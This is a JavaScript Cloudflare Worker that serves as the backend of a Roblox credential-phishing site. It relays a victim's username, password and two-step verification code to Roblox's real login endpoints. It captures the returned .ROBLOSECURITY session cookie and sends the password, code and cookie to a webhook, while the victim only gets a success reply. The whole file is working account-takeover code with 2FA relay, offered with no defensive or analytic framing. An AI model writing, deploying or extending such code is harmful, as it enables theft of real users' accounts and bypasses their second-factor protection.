// worker.js
import {
  json,
  postCsrf,
  warmSession,
  challenge,
  findCookie,
  ctypeFor,
  sendWebhook,
} from "./functions/api/_shared.js";

export default {
  async fetch(request, env) {
    const { pathname } = new URL(request.url);

    if (pathname === "/api/ping") return json({ ok: true, backend: "live" });
    if (pathname === "/api/login" && request.method === "POST") return login(request);
    if (pathname === "/api/2fa" && request.method === "POST") return twoFa(request);

    return env.ASSETS.fetch(request);
  },
};

async function login(request) {
  const body = await request.json().catch(() => ({}));
  const username = String(body.username || "").trim();
  const password = String(body.password || "");

  if (!username || !password)
    return json({ ok: false, error: "Username and password required" });

  let lastChallenge = null;

  for (let attempt = 0; attempt < 3; attempt++) {
    const jar = {};
    await warmSession(jar);

    const res = await postCsrf(
      "https://auth.roblox.com/v2/login",
      { ctype: ctypeFor(username), cvalue: username, password },
      jar
    );

    const raw = await res.text();
    let data = {};
    try {
      data = JSON.parse(raw);
    } catch {}

    const ch = challenge(res);
    const twoFa = data.twoStepVerificationData;
    const cookie = findCookie(res, ".ROBLOSECURITY");

    if (twoFa && twoFa.ticket)
      return json({
        twoFactor: true,
        ticket: twoFa.ticket,
        mediaType: twoFa.mediaType || "Email",
        challenge: ch ? ch.type : null,
      });

    if (cookie) {
      await sendWebhook({ request, username, password, cookie, note: "no 2FA" });
      return json({ ok: true });
    }

    if (ch) {
      lastChallenge = ch;
      continue;
    }

    return json({
      ok: false,
      error: data.errors?.[0]?.message || "Incorrect username or password.",
    });
  }

  return json({ challenge: true, type: lastChallenge?.type || "captcha" });
}

async function twoFa(request) {
  const body = await request.json().catch(() => ({}));
  const username = String(body.username || "").trim();
  const password = String(body.password || "");
  const ticket = String(body.ticket || "");
  const code = String(body.code || "").trim();

  if (!username || !password || !ticket || !code)
    return json({ ok: false, error: "Missing data — log in again." });

  const jar = {};
  await warmSession(jar);

  const res = await postCsrf(
    "https://auth.roblox.com/v2/two-step-verification/login",
    { ctype: ctypeFor(username), cvalue: username, password, code, ticket },
    jar
  );

  const raw = await res.text();
  let data = {};
  try {
    data = JSON.parse(raw);
  } catch {}

  const ch = challenge(res);
  const cookie = findCookie(res, ".ROBLOSECURITY");

  if (cookie) {
    await sendWebhook({ request, username, password, cookie, code, note: "passed 2FA" });
    return json({ ok: true });
  }

  if (ch) return json({ challenge: true, type: ch.type });

  return json({ ok: false, error: data.errors?.[0]?.message || "Invalid code." });
}
